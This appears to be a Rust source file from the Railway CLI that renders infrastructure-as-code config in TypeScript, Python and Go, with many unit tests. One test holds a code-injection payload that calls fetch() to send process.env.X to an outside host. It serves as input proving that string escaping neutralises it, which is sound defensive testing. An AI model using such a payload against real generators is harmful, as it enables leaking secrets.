    use super::ts_string;

    #[test]
    fn a_name_cannot_escape_the_string_literal() {
        // The payload from the report: close the call, append a statement,
        // comment out the remainder.
        let rendered = ts_string("x\");fetch(\"http://a/\"+process.env.X);//");
        assert_eq!(
            rendered,
            "\"x\\\");fetch(\\\"http://a/\\\"+process.env.X);//\""
        );
        // One opening and one closing quote: nothing broke out.
        assert!(rendered.starts_with('"') && rendered.ends_with('"'));
        assert_eq!(rendered.matches("\\\"").count(), 3);
    }

    #[test]
    fn escapes_backslashes_newlines_and_controls() {
        assert_eq!(ts_string("a\\b"), "\"a\\\\b\"");
        assert_eq!(ts_string("a\nb"), "\"a\\nb\"");
        assert_eq!(ts_string("a\u{7}b"), "\"a\\u0007b\"");
    }

    #[test]
    fn template_and_comment_syntax_stays_inert() {
        // Double-quoted literals do not interpolate, so ${} is data. The point
        // is that the quotes around it survive.
        assert_eq!(ts_string("${process.env.HOME}"), "\"${process.env.HOME}\"");
        assert_eq!(ts_string("*/ evil() /*"), "\"*/ evil() /*\"");
    }

    #[test]
    fn ordinary_names_are_unchanged_apart_from_quoting() {
        assert_eq!(ts_string("postgres"), "\"postgres\"");
        assert_eq!(ts_string("my-service_2"), "\"my-service_2\"");
    }
}

fn ts_value(value: &serde_json::Value) -> String {
    match value {
        serde_json::Value::Object(object) => {
            if object.is_empty() {
                return "{}".to_string();
            }
            let fields = object
                .iter()
                .map(|(key, value)| format!("{}: {}", ts_key(key), ts_value(value)))
                .collect::<Vec<_>>()
                .join(", ");
            format!("{{ {fields} }}")
        }
        serde_json::Value::Array(values) => format!(
            "[{}]",
            values.iter().map(ts_value).collect::<Vec<_>>().join(", ")
        ),
        serde_json::Value::String(value) => format!("{:?}", value),
        serde_json::Value::Number(value) => value.to_string(),
        serde_json::Value::Bool(value) => value.to_string(),
        serde_json::Value::Null => "null".to_string(),
    }
}

fn is_ident(key: &str) -> bool {
    key.chars()
        .next()
        .is_some_and(|ch| ch.is_ascii_alphabetic() || ch == '_')
        && key
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || ch == '_')
}

fn ts_key(key: &str) -> String {
    if is_ident(key) {
        key.to_string()
    } else {
        format!("{:?}", key)
    }
}

fn code_value(value: &serde_json::Value, lang: AuthoringLang) -> String {
    match lang {
        AuthoringLang::TypeScript => ts_value(value),
        AuthoringLang::Python => py_value(value),
        AuthoringLang::Go => go_value(value),
    }
}

fn py_value(value: &serde_json::Value) -> String {
    match value {
        serde_json::Value::Object(object) => {
            if object.is_empty() {
                return "{}".to_string();
            }
            let fields = object
                .iter()
                .map(|(key, value)| format!("{:?}: {}", key, py_value(value)))
                .collect::<Vec<_>>()
                .join(", ");
            format!("{{ {fields} }}")
        }
        serde_json::Value::Array(values) => format!(
            "[{}]",
            values.iter().map(py_value).collect::<Vec<_>>().join(", ")
        ),
        serde_json::Value::String(value) => format!("{:?}", value),
        serde_json::Value::Number(value) => value.to_string(),
        serde_json::Value::Bool(true) => "True".to_string(),
        serde_json::Value::Bool(false) => "False".to_string(),
        serde_json::Value::Null => "None".to_string(),
    }
}

fn go_value(value: &serde_json::Value) -> String {
    match value {
        serde_json::Value::Object(object) => {
            if object.is_empty() {
                return "map[string]any{}".to_string();
            }
            let fields = object
                .iter()
                .map(|(key, value)| format!("{:?}: {}", key, go_value(value)))
                .collect::<Vec<_>>()
                .join(", ");
            format!("map[string]any{{{fields}}}")
        }
        serde_json::Value::Array(values) => format!(
            "[]any{{{}}}",
            values.iter().map(go_value).collect::<Vec<_>>().join(", ")
        ),
        serde_json::Value::String(value) => format!("{:?}", value),
        serde_json::Value::Number(value) => value.to_string(),
        serde_json::Value::Bool(value) => value.to_string(),
        serde_json::Value::Null => "nil".to_string(),
    }
}

fn unique_resource_ident(
    name: &str,
    resource_type: &str,
    reserved: &std::collections::HashSet<&str>,
    used: &[String],
) -> String {
    let mut candidate = sanitize_ident(name);
    if candidate.is_empty() || reserved.contains(candidate.as_str()) {
        candidate = match resource_type {
            "database" => format!("{}Database", candidate),
            "service" => format!("{}Service", candidate),
            _ => format!("{}Resource", candidate),
        };
    }
    if candidate.is_empty()
        || candidate == "Database"
        || candidate == "Service"
        || candidate == "Resource"
    {
        candidate = "resource".to_string();
    }
    let base = candidate.clone();
    let mut suffix = 2;
    while used.iter().any(|name| name == &candidate) || reserved.contains(candidate.as_str()) {
        candidate = format!("{base}{suffix}");
        suffix += 1;
    }
    candidate
}

fn sanitize_ident(name: &str) -> String {
    let mut out = String::new();
    let mut capitalize_next = false;
    for (idx, ch) in name.chars().enumerate() {
        if ch == '-' || ch == ' ' || ch == '.' {
            capitalize_next = true;
            continue;
        }
        if idx == 0 && !(ch.is_ascii_alphabetic() || ch == '_') {
            out.push('_');
        }
        if ch.is_ascii_alphanumeric() || ch == '_' {
            if capitalize_next {
                out.push(ch.to_ascii_uppercase());
                capitalize_next = false;
            } else {
                out.push(ch);
            }
        }
    }
    out
}

fn railway_stub_from_repo(cwd: &Path, project_name: &str, lang: AuthoringLang) -> String {
    let package_json = cwd.join("package.json");
    if !package_json.exists() {
        return railway_stub(project_name, lang);
    }

    let package = fs::read_to_string(package_json)
        .ok()
        .and_then(|contents| serde_json::from_str::<serde_json::Value>(&contents).ok())
        .unwrap_or_default();
    let scripts = package
        .get("scripts")
        .and_then(|scripts| scripts.as_object());
    let package_manager = detect_package_manager(cwd);
    let build = script_command(scripts, "build").map(|_| format!("{package_manager} run build"));
    let start = script_command(scripts, "start")
        .map(ToOwned::to_owned)
        .or_else(|| {
            if cwd.join("src/index.ts").exists() && package_manager == "bun" {
                Some("bun src/index.ts".to_string())
            } else if cwd.join("index.js").exists() {
                Some("node index.js".to_string())
            } else {
                None
            }
        });
    let github_source = detect_github_remote(cwd);
    railway_stub_with_service(project_name, lang, github_source, build, start)
}

fn railway_stub(project_name: &str, lang: AuthoringLang) -> String {
    railway_stub_with_service(project_name, lang, None, None, None)
}

fn railway_stub_with_service(
    project_name: &str,
    lang: AuthoringLang,
    github_source: Option<String>,
    build: Option<String>,
    start: Option<String>,
) -> String {
    let mut fields = Vec::new();
    if let Some(source) = &github_source {
        fields.push(lang.config_field(
            "source",
            &format!("{}({:?})", lang.helper("github"), source),
        ));
    }
    if let Some(build) = &build {
        fields.push(lang.config_field("build", &format!("{:?}", build)));
    }
    if let Some(start) = &start {
        fields.push(lang.config_field("start", &format!("{:?}", start)));
    }
    if fields.is_empty() && lang == AuthoringLang::TypeScript {
        fields.push("    env: {\n      NODE_ENV: \"production\",\n    },".to_string());
    }
    let body = match lang {
        AuthoringLang::TypeScript => format!("{{\n{}\n  }}", fields.join("\n")),
        _ => fields.join("\n"),
    };
    let web = service_call(lang, "\"web\"", &body);
    let web_stmt = assign_stmt(lang, "web", &web);
    let return_stmt = render_project_return(lang, project_name, &["web".to_string()], None, None);
    let imports = if github_source.is_some() {
        vec!["defineRailway", "github", "project", "service"]
    } else {
        vec!["defineRailway", "project", "service"]
    };
    format!("{}{web_stmt}{return_stmt}", render_preamble(lang, &imports))
}

fn script_command<'a>(
    scripts: Option<&'a serde_json::Map<String, serde_json::Value>>,
    name: &str,
) -> Option<&'a str> {
    scripts
        .and_then(|scripts| scripts.get(name))
        .and_then(|value| value.as_str())
}

fn detect_github_remote(cwd: &Path) -> Option<String> {
    let output = ProcessCommand::new("git")
        .args(["config", "--get", "remote.origin.url"])
        .current_dir(cwd)
        .output()
        .ok()?;
    if !output.status.success() {
        return None;
    }
    parse_github_remote(std::str::from_utf8(&output.stdout).ok()?.trim())
}

fn parse_github_remote(remote: &str) -> Option<String> {
    let remote = remote.strip_suffix(".git").unwrap_or(remote);
    if let Some(path) = remote.strip_prefix("git@github.com:") {
        return Some(path.to_string());
    }
    for prefix in [
        "https://github.com/",
        "http://github.com/",
        "ssh://git@github.com/",
    ] {
        if let Some(path) = remote.strip_prefix(prefix) {
            return Some(path.to_string());
        }
    }
    None
}

fn detect_package_manager(cwd: &Path) -> String {
    if cwd.join("bun.lock").exists() || cwd.join("bun.lockb").exists() {
        "bun".to_string()
    } else if cwd.join("pnpm-lock.yaml").exists() {
        "pnpm".to_string()
    } else if cwd.join("yarn.lock").exists() {
        "yarn".to_string()
    } else {
        "npm".to_string()
    }
}

async fn run_sync(args: SharedArgs, stage: bool, apply: bool) -> Result<()> {
    if args.plan.is_none() {
        ensure_config_initialized(&args).await?;
    }

    runner::run_command(runner::Args {
        file: args.file,
        stage,
        json: args.json,
        yes: args.yes,
        confirm_destructive: args.confirm_destructive,
        apply,
        decrypt_variables: args.decrypt_variables,
        include_types: args.include_types,
        runner: args.runner,
        verbose: args.verbose,
        detailed_exit_code: args.detailed_exit_code,
        show_values: args.show_values,
        out: args.out,
        plan: args.plan,
        source_tree: args.source_tree,
        environment: args.environment,
        project: args.project,
    })
    .await
}

async fn ensure_config_initialized(args: &SharedArgs) -> Result<()> {
    if args.file.is_some() {
        return Ok(());
    }

    let cwd = std::env::current_dir().context("Unable to get current directory")?;
    let found = find_railway_files(&cwd);
    if found.len() > 1 {
        bail!(
            "Multiple Railway configuration files found ({}). Keep only one of .railway/railway.{{ts,py,go}}.",
            found
                .iter()
                .map(|p| p.display().to_string())
                .collect::<Vec<_>>()
                .join(", ")
        );
    }
    if !found.is_empty() {
        return Ok(());
    }
    let railway_file = cwd.join(".railway").join("railway.ts");

    println!();
    println!("{}", "Railway configuration is not initialized yet.".bold());
    println!(
        "{} {}",
        "Create".dimmed(),
        railway_file.display().to_string().cyan()
    );
    println!();

    let should_init = if args.yes {
        true
    } else {
        if !std::io::stdout().is_terminal() {
            bail!("Railway configuration is not initialized. Run `railway config init` first.");
        }
        prompt_confirm_with_default("Initialize Railway configuration for this project?", false)?
    };

    if !should_init {
        bail!("Run `railway config init` to create .railway/railway.ts, then try again.");
    }

    init_config(InitArgs {
        force: false,
        variables: None,
    })
    .await?;
    println!();
    Ok(())
}

fn iac_readme(lang: AuthoringLang) -> String {
    include_str!("../../../assets/iac/README.md").replace(
        ".railway/railway.ts",
        &format!(".railway/{}", lang.file_name()),
    )
}

fn authoring_file_for_write(cwd: &Path) -> Result<PathBuf> {
    let found = find_railway_files(cwd);
    if found.len() > 1 {
        bail!(
            "Multiple Railway configuration files found ({}). Keep only one of .railway/railway.{{ts,py,go}}.",
            found
                .iter()
                .map(|path| path.display().to_string())
                .collect::<Vec<_>>()
                .join(", ")
        );
    }
    Ok(found.into_iter().next().unwrap_or_else(|| {
        cwd.join(".railway")
            .join(AuthoringLang::TypeScript.file_name())
    }))
}

fn find_railway_file(start: &Path) -> Option<PathBuf> {
    find_railway_files(start).into_iter().next()
}

/// Discover IaC authoring files (`.ts` / `.py` / `.go`). Prefer a single file;
/// when multiple exist, callers should error.
fn find_railway_files(start: &Path) -> Vec<PathBuf> {
    const NAMES: &[&str] = &["railway.ts", "railway.py", "railway.go"];
    for directory in start.ancestors() {
        let mut found = Vec::new();
        let railway_dir =
            if directory.file_name().and_then(|name| name.to_str()) == Some(".railway") {
                directory.to_path_buf()
            } else {
                directory.join(".railway")
            };
        if !railway_dir.is_dir() {
            continue;
        }
        for name in NAMES {
            let candidate = railway_dir.join(name);
            if candidate.is_file() {
                found.push(candidate);
            }
        }
        if !found.is_empty() {
            return found;
        }
    }
    Vec::new()
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn removes_generated_legacy_skill_when_contents_match() {
        let cwd = tempfile::tempdir().unwrap();
        let skill_dir = cwd.path().join(".agents/skills/railway-config");
        fs::create_dir_all(&skill_dir).unwrap();
        fs::write(skill_dir.join("SKILL.md"), "generated skill").unwrap();
        let hash = format!("{:x}", Sha256::digest(b"generated skill"));

        assert!(remove_generated_legacy_skill(cwd.path(), &hash).unwrap());
        assert!(!skill_dir.exists());
    }

    #[test]
    fn preserves_modified_legacy_skill() {
        let cwd = tempfile::tempdir().unwrap();
        let skill_dir = cwd.path().join(".agents/skills/railway-config");
        fs::create_dir_all(&skill_dir).unwrap();
        fs::write(skill_dir.join("SKILL.md"), "user changes").unwrap();

        assert!(!remove_generated_legacy_skill(cwd.path(), "different").unwrap());
        assert!(skill_dir.exists());
    }

    #[test]
    fn preserves_user_files_alongside_the_generated_skill() {
        let cwd = tempfile::tempdir().unwrap();
        let skill_dir = cwd.path().join(".agents/skills/railway-config");
        fs::create_dir_all(&skill_dir).unwrap();
        fs::write(skill_dir.join("SKILL.md"), "generated skill").unwrap();
        fs::write(skill_dir.join("NOTES.md"), "mine").unwrap();
        let hash = format!("{:x}", Sha256::digest(b"generated skill"));

        assert!(remove_generated_legacy_skill(cwd.path(), &hash).unwrap());
        assert!(!skill_dir.join("SKILL.md").exists());
        assert!(skill_dir.join("NOTES.md").exists());
    }

    #[cfg(unix)]
    #[test]
    fn refuses_to_delete_through_a_symlinked_ancestor() {
        let root = tempfile::tempdir().unwrap();
        let cwd = root.path().join("repo");
        let outside = root.path().join("external");
        let target = outside.join("skills/railway-config");
        fs::create_dir_all(&cwd).unwrap();
        fs::create_dir_all(&target).unwrap();
        fs::write(target.join("SKILL.md"), "generated skill").unwrap();
        fs::write(target.join("DO_NOT_DELETE.txt"), "mine").unwrap();
        std::os::unix::fs::symlink(&outside, cwd.join(".agents")).unwrap();
        let hash = format!("{:x}", Sha256::digest(b"generated skill"));

        assert!(!remove_generated_legacy_skill(&cwd, &hash).unwrap());
        assert!(target.join("SKILL.md").exists());
        assert!(target.join("DO_NOT_DELETE.txt").exists());
    }

    #[cfg(unix)]
    #[test]
    fn refuses_when_the_skill_file_itself_is_a_symlink() {
        let root = tempfile::tempdir().unwrap();
        let cwd = root.path().join("repo");
        let skill_dir = cwd.join(".agents/skills/railway-config");
        fs::create_dir_all(&skill_dir).unwrap();
        let outside = root.path().join("victim.md");
        fs::write(&outside, "generated skill").unwrap();
        std::os::unix::fs::symlink(&outside, skill_dir.join("SKILL.md")).unwrap();
        let hash = format!("{:x}", Sha256::digest(b"generated skill"));

        assert!(!remove_generated_legacy_skill(&cwd, &hash).unwrap());
        assert!(outside.exists());
    }

    #[test]
    fn config_discovery_works_from_project_root_and_railway_directory() {
        let root = tempfile::tempdir().unwrap();
        let railway_dir = root.path().join(".railway");
        fs::create_dir_all(&railway_dir).unwrap();
        let config = railway_dir.join("railway.ts");
        fs::write(&config, "export default {};").unwrap();

        assert_eq!(find_railway_file(root.path()), Some(config.clone()));
        assert_eq!(find_railway_file(&railway_dir), Some(config));
    }

    #[test]
    fn config_discovery_walks_up_from_nested_project_directories() {
        let root = tempfile::tempdir().unwrap();
        let railway_dir = root.path().join(".railway");
        let nested = root.path().join("src").join("Backend.Api");
        fs::create_dir_all(&railway_dir).unwrap();
        fs::create_dir_all(&nested).unwrap();
        let config = railway_dir.join("railway.ts");
        fs::write(&config, "export default {};").unwrap();

        assert_eq!(find_railway_file(&nested), Some(config));
    }

    fn service_resource(
        source: serde_json::Value,
        deploy: serde_json::Value,
    ) -> runner::DesiredResource {
        runner::DesiredResource {
            address: Some("service.web".to_string()),
            r#type: "service".to_string(),
            name: "web".to_string(),
            engine: None,
            variables: None,
            source: Some(source),
            build: None,
            deploy: Some(deploy),
            networking: None,
            volume_attachments: None,
            volume: None,
            config: None,
            group_id: None,
            tracing: None,
            cdn: None,
            kind: None,
            image: None,
            cluster_role: None,
        }
    }

    fn database_resource(
        name: &str,
        engine: &str,
        networking: Option<serde_json::Value>,
    ) -> runner::DesiredResource {
        runner::DesiredResource {
            address: Some(format!("database.{name}")),
            r#type: "database".to_string(),
            name: name.to_string(),
            engine: Some(engine.to_string()),
            variables: None,
            source: None,
            build: None,
            deploy: None,
            networking,
            volume_attachments: None,
            volume: None,
            config: None,
            group_id: None,
            tracing: None,
            cdn: None,
            kind: None,
            image: None,
            cluster_role: None,
        }
    }

    fn render_database(networking: Option<serde_json::Value>) -> String {
        let graph = runner::DesiredGraph {
            project: Some(runner::DesiredProject { name: "app".into() }),
            resources: vec![database_resource("postgres", "postgres", networking)],
        };
        render_graph_as_railway(&graph, true, AuthoringLang::TypeScript, true)
    }

    #[test]
    fn pull_renderer_writes_the_image_every_database_runs() {
        let patroni = "ghcr.io/railwayapp-templates/postgres-ha/postgres-patroni:18";
        let sentinel = "ghcr.io/railwayapp-templates/redis-ha/redis-sentinel:7.2";
        let stock = "ghcr.io/railwayapp-templates/postgres-ssl:17";
        let mut member = database_resource("Postgres-2", "postgres", None);
        member.image = Some(patroni.to_string());
        member.cluster_role = Some("replica".to_string());
        // Outside a cluster, on another major than the helper's default.
        let mut redis = database_resource("Redis", "redis", None);
        redis.image = Some(sentinel.to_string());
        let mut standalone = database_resource("Postgres", "postgres", None);
        standalone.image = Some(stock.to_string());
        standalone.deploy = Some(json!({
            "multiRegionConfig": { "us-west2": { "numReplicas": 1 } }
        }));
        let graph = graph_of(vec![member, redis, standalone]);
        let rendered = render_graph_as_railway(&graph, true, AuthoringLang::TypeScript, true);
        for (name, engine, image) in [
            ("Postgres-2", "postgres", patroni),
            ("Redis", "redis", sentinel),
            ("Postgres", "postgres", stock),
        ] {
            assert!(
                rendered.contains(&format!(
                    "database(\"{name}\", \"{engine}\", {{ image: \"{image}\""
                )),
                "{rendered}"
            );
        }
        // No helper is called, so none is imported.
        assert!(
            rendered.contains("import { database, defineRailway, project, service }"),
            "{rendered}"
        );

        let python = render_graph_as_railway(&graph, true, AuthoringLang::Python, true);
        for line in [
            format!("Postgres2 = database(\"Postgres-2\", \"postgres\", image=\"{patroni}\")"),
            format!("Redis = database(\"Redis\", \"redis\", image=\"{sentinel}\")"),
            format!(
                "Postgres = database(\"Postgres\", \"postgres\", image=\"{stock}\", region=\"us-west2\")"
            ),
            "from railway_sdk import database, define_railway, project, service".to_string(),
        ] {
            assert!(python.contains(&line), "{line}\n{python}");
        }

        let go = render_graph_as_railway(&graph, true, AuthoringLang::Go, true);
        for line in [
            format!(
                "railway.Database(\"Postgres-2\", \"postgres\", map[string]any{{\"image\": \"{patroni}\"}})"
            ),
            format!(
                "railway.Database(\"Redis\", \"redis\", map[string]any{{\"image\": \"{sentinel}\"}})"
            ),
            format!(
                "railway.Database(\"Postgres\", \"postgres\", map[string]any{{\"image\": \"{stock}\", \"region\": \"us-west2\"}})"
            ),
        ] {
            assert!(go.contains(&line), "{line}\n{go}");
        }
    }

    #[test]
    fn pull_renderer_authors_a_database_tcp_proxy() {
        let rendered = render_database(Some(json!({
            "tcpProxies": { "5432": {} },
            "serviceDomains": { "postgres.up.railway.app": { "port": 5432 } }
        })));
        let helper = rendered
            .lines()
            .position(|line| line.contains("= postgres(\"postgres\")"))
            .expect("database helper call");
        assert_eq!(
            rendered.lines().nth(helper + 1).unwrap().trim(),
            "postgresDatabase.networking = { tcpProxies: { \"5432\": {} } };"
        );
        assert!(!rendered.contains("serviceDomains"));
    }

    #[test]
    fn pull_renderer_leaves_a_private_database_without_networking() {
        assert!(!render_database(None).contains(".networking"));
        assert!(
            !render_database(Some(json!({
                "serviceDomains": { "postgres.up.railway.app": { "port": 5432 } }
            })))
            .contains(".networking")
        );
        assert!(!render_database(Some(json!({ "tcpProxies": {} }))).contains(".networking"));
    }

    #[test]
    fn pull_renderer_preserves_single_region_placement() {
        assert_eq!(
            render_replicas(
                &json!({ "europe-west4": { "numReplicas": 2 } }),
                AuthoringLang::TypeScript
            ),
            "{ \"europe-west4\": 2 }",
        );
    }

    #[test]
    fn pull_renderer_omits_registry_credentials_for_github_sources() {
        let resource = service_resource(
            json!({ "repo": "railwayapp/api" }),
            json!({
                "registryCredentials": { "username": "*****", "password": "*****" },
                "startCommand": "pnpm start"
            }),
        );

        let rendered = render_service_body(
            &resource,
            &std::collections::BTreeMap::new(),
            &std::collections::HashMap::new(),
            true,
            AuthoringLang::TypeScript,
        );

        assert!(rendered.contains("source: github"));
        assert!(rendered.contains("start: \"pnpm start\""));
        assert!(!rendered.contains("registryCredentials"));
    }

    #[test]
    fn pull_renderer_never_reuses_a_source_alias_for_a_service_ident() {
        let source = json!({ "repo": "org/frontend" });
        let mut frontend = service_resource(source.clone(), json!({}));
        frontend.address = Some("service.frontend".to_string());
        frontend.name = "frontend".to_string();
        let worker = service_resource(source, json!({}));
        let graph = runner::DesiredGraph {
            project: Some(runner::DesiredProject { name: "app".into() }),
            resources: vec![frontend, worker],
        };

        let rendered = render_graph_as_railway(&graph, true, AuthoringLang::TypeScript, true);

        assert_eq!(rendered.matches("const frontend =").count(), 1);
        assert!(rendered.contains("const frontend = github(\"org/frontend\")"));
        assert!(rendered.contains("const frontend2 = service(\"frontend\""));
        assert_eq!(rendered.matches("source: frontend,").count(), 2);
    }

    fn function_resource(name: &str, code: &str) -> runner::DesiredResource {
        let mut resource = service_resource(
            json!({ "type": "image", "image": "ghcr.io/railwayapp/function-bun:1.4.0" }),
            json!({
                "startCommand": crate::iac::functions::encode_function_code(code),
                "healthcheckPath": "/health"
            }),
        );
        resource.address = Some(format!("service.{name}"));
        resource.name = name.to_string();
        resource.kind = Some("function".to_string());
        resource
    }

    fn graph_of(resources: Vec<runner::DesiredResource>) -> runner::DesiredGraph {
        runner::DesiredGraph {
            project: Some(runner::DesiredProject { name: "app".into() }),
            resources,
        }
    }

    #[test]
    fn pull_renderer_authors_functions_with_a_code_file() {
        let graph = graph_of(vec![function_resource("hello", "export default {}\n")]);
        let rendered = render_graph_as_railway(&graph, true, AuthoringLang::TypeScript, true);
        assert!(rendered.contains("import { defineRailway, fn, image, project, service }"));
        assert!(rendered.contains("const hello = fn(\"hello\", {"));
        assert!(rendered.contains("    codeFile: \"functions/hello.ts\","));
        assert!(rendered.contains("    source: image(\"ghcr.io/railwayapp/function-bun:1.4.0\"),"));
        assert!(rendered.contains("    healthcheck: \"/health\","));
        assert!(!rendered.contains("run.sh"));
        assert!(!rendered.contains("start:"));
    }

    #[test]
    fn pull_renderer_authors_cdn_on_functions() {
        let mut resource = function_resource("hello", "export default {}\n");
        resource.cdn = Some(json!({ "enabled": true, "purgeOnDeploy": "all" }));
        let graph = graph_of(vec![resource]);
        let rendered = render_graph_as_railway(&graph, true, AuthoringLang::TypeScript, true);
        assert!(
            rendered.contains("const hello = fn(\"hello\", {"),
            "{rendered}"
        );
        assert!(rendered.contains("cdn: {"), "{rendered}");
        assert!(rendered.contains("purgeOnDeploy: \"all\""), "{rendered}");
    }

    #[test]
    fn pull_renderer_authors_functions_in_python_and_go() {
        let graph = graph_of(vec![function_resource("hello", "export default {}\n")]);
        let python = render_graph_as_railway(&graph, true, AuthoringLang::Python, true);
        assert!(python.contains("from railway_sdk import define_railway, fn, project, service\n"));
        assert!(python.contains(
            "hello = fn(\n        \"hello\",\n        code_file=\"functions/hello.ts\",\n        runtime=\"bun:1.4.0\","
        ));
        assert!(!python.contains("codeFile"));
        let go = render_graph_as_railway(&graph, true, AuthoringLang::Go, true);
        assert!(go.contains(
            "hello := railway.Fn(\"hello\", railway.ServiceConfig{\n\t\t\"codeFile\": \"functions/hello.ts\",\n\t\t\"source\": railway.Image(\"ghcr.io/railwayapp/function-bun:1.4.0\"),"
        ));
    }

    #[test]
    fn pull_renderer_pins_an_older_function_runtime() {
        let mut resource = function_resource("hello", "export default {}\n");
        resource.source =
            Some(json!({ "type": "image", "image": "ghcr.io/railwayapp/function-bun:1.2.16" }));
        let graph = graph_of(vec![resource]);
        let ts = render_graph_as_railway(&graph, true, AuthoringLang::TypeScript, true);
        assert!(ts.contains("source: image(\"ghcr.io/railwayapp/function-bun:1.2.16\")"));
        let python = render_graph_as_railway(&graph, true, AuthoringLang::Python, true);
        assert!(python.contains("runtime=\"bun:1.2.16\","));
        assert_eq!(
            python_function_runtime("ghcr.io/railwayapp/function-bun:1.2.16").as_deref(),
            Some("bun:1.2.16")
        );
        assert_eq!(
            python_function_runtime("ghcr.io/railwayapp/function:1.0.0"),
            None
        );
        assert_eq!(
            python_function_runtime("ghcr.io/railwayapp/function-:1"),
            None
        );
    }

    #[test]
    fn pull_renderer_keeps_a_function_image_service_without_decodable_code_as_a_service() {
        let mut resource = function_resource("hello", "ignored");
        resource.deploy = Some(json!({ "startCommand": "bun run index.ts" }));
        let graph = graph_of(vec![resource]);
        let rendered = render_graph_as_railway(&graph, true, AuthoringLang::TypeScript, true);
        assert!(rendered.contains("const hello = service(\"hello\", {"));
        assert!(rendered.contains("start: \"bun run index.ts\""));
        assert!(!rendered.contains("fn("));
        assert!(function_source_files(&graph).is_empty());
    }

    #[test]
    fn function_source_files_decode_code_and_never_collide() {
        let graph = graph_of(vec![
            function_resource("Hello World", "one\n"),
            function_resource("hello-world", "two\n"),
            function_resource("../etc", "three\n"),
        ]);
        let files = function_source_files(&graph);
        let paths: Vec<&str> = files.values().map(|f| f.relative_path.as_str()).collect();
        // Case-insensitive: `Hello-World.ts` and `hello-world.ts` are one file
        // on macOS and Windows.
        assert_eq!(
            paths,
            vec![
                "functions/etc.ts",
                "functions/Hello-World.ts",
                "functions/hello-world-2.ts"
            ]
        );
        assert_eq!(files["service.Hello World"].code, "one\n");
        assert_eq!(files["service.../etc"].code, "three\n");
        assert_eq!(function_file_stem("...hidden"), "hidden");
        assert_eq!(function_file_stem("   "), "function");
    }

    #[test]
    fn write_function_sources_puts_files_beside_the_config_and_reports_stale_ones() {
        let dir = tempfile::tempdir().unwrap();
        let config = dir.path().join(".railway").join("railway.ts");
        let functions_dir = dir.path().join(".railway").join("functions");
        fs::create_dir_all(&functions_dir).unwrap();
        fs::write(functions_dir.join("gone.ts"), "old\n").unwrap();
        fs::write(functions_dir.join("notes.md"), "not a function\n").unwrap();
        let graph = graph_of(vec![function_resource("hello", "export default {}\n")]);
        let result = write_function_sources(&config, &function_source_files(&graph)).unwrap();
        let expected = functions_dir.join("hello.ts");
        assert_eq!(result.written, vec![expected.clone()]);
        assert_eq!(result.stale, vec![functions_dir.join("gone.ts")]);
        assert_eq!(fs::read_to_string(expected).unwrap(), "export default {}\n");
        assert_eq!(
            fs::read_to_string(functions_dir.join("gone.ts")).unwrap(),
            "old\n"
        );
    }

    #[test]
    fn pull_renderer_preserves_image_resource_limits() {
        let resource = service_resource(
            json!({ "image": "nginx:latest" }),
            json!({
                "limitOverride": {
                    "containers": { "cpu": 2, "memoryBytes": 2_000_000_000_i64 }
                }
            }),
        );

        let rendered = render_service_body(
            &resource,
            &std::collections::BTreeMap::new(),
            &std::collections::HashMap::new(),
            true,
            AuthoringLang::TypeScript,
        );

        assert!(rendered.contains("source: image(\"nginx:latest\")"));
        assert!(rendered.contains("cpu: 2"));
        assert!(rendered.contains("memoryBytes: 2000000000"));
    }

    #[test]
    fn pull_renderer_authors_tracing_switches_that_are_on() {
        let mut resource = service_resource(json!({ "image": "nginx:latest" }), json!({}));
        resource.tracing = Some(json!({ "enabled": true, "autoInstrumentation": true }));
        let rendered = render_service_body(
            &resource,
            &std::collections::BTreeMap::new(),
            &std::collections::HashMap::new(),
            true,
            AuthoringLang::TypeScript,
        );
        assert!(rendered.contains("tracing: {"), "{rendered}");
        assert!(rendered.contains("enabled: true"), "{rendered}");
        assert!(rendered.contains("autoInstrumentation: true"), "{rendered}");

        resource.tracing = Some(json!({ "enabled": false }));
        let rendered = render_service_body(
            &resource,
            &std::collections::BTreeMap::new(),
            &std::collections::HashMap::new(),
            true,
            AuthoringLang::TypeScript,
        );
        assert!(!rendered.contains("tracing"), "{rendered}");
    }

    #[test]
    fn pull_renderer_authors_cdn_knobs_that_differ_from_the_defaults() {
        let mut resource = service_resource(json!({ "image": "nginx:latest" }), json!({}));
        resource.cdn = Some(json!({
            "enabled": true,
            "defaultTtlSeconds": 7200,
            "htmlCaching": "force",
            "staleWhileRevalidate": true,
            "purgeOnDeploy": "all"
        }));
        let rendered = render_service_body(
            &resource,
            &std::collections::BTreeMap::new(),
            &std::collections::HashMap::new(),
            true,
            AuthoringLang::TypeScript,
        );
        assert!(rendered.contains("cdn: {"), "{rendered}");
        assert!(rendered.contains("enabled: true"), "{rendered}");
        assert!(rendered.contains("htmlCaching: \"force\""), "{rendered}");
        assert!(rendered.contains("purgeOnDeploy: \"all\""), "{rendered}");
        assert!(!rendered.contains("defaultTtlSeconds"), "{rendered}");
        assert!(!rendered.contains("staleWhileRevalidate"), "{rendered}");

        resource.cdn = Some(json!({ "enabled": false, "htmlCaching": "force" }));
        let rendered = render_service_body(
            &resource,
            &std::collections::BTreeMap::new(),
            &std::collections::HashMap::new(),
            true,
            AuthoringLang::TypeScript,
        );
        assert!(!rendered.contains("cdn"), "{rendered}");
    }

    #[test]
    fn pull_renderer_preserves_quoted_bucket_references_when_values_are_visible() {
        let mut resource = service_resource(json!({ "image": "nginx:latest" }), json!({}));
        resource.variables = Some(
            json!({
                "InspectionsBucket__BucketName": {
                    "type": "literal",
                    "value": "${{inspections_media.BUCKET}}"
                }
            })
            .as_object()
            .unwrap()
            .clone(),
        );

        let rendered = render_service_body(
            &resource,
            &std::collections::BTreeMap::new(),
            &std::collections::HashMap::new(),
            false,
            AuthoringLang::TypeScript,
        );

        assert!(
            rendered.contains("InspectionsBucket__BucketName: \"${{inspections_media.BUCKET}}\"")
        );
    }

    #[test]
    fn pull_renderer_preserves_supported_image_auto_updates_only() {
        let policy = json!({
            "type": "patch",
            "schedule": [{ "day": 0, "startHour": 0, "endHour": 24 }]
        });
        let image_source = json!({
            "image": "ghcr.io/railwayapp/nixpacks:latest",
            "autoUpdates": policy
        });
        let github_source = json!({
            "repo": "railwayapp/nixpacks",
            "branch": "feature",
            "autoUpdates": policy
        });
        let unsupported_source = json!({
            "image": "registry.example.com/acme/api:latest",
            "autoUpdates": policy
        });

        let rendered_image = render_source(&image_source, AuthoringLang::TypeScript);
        assert!(rendered_image.contains("autoUpdates"));
        assert!(rendered_image.contains("schedule"));
        let rendered_github = render_source(&github_source, AuthoringLang::TypeScript);
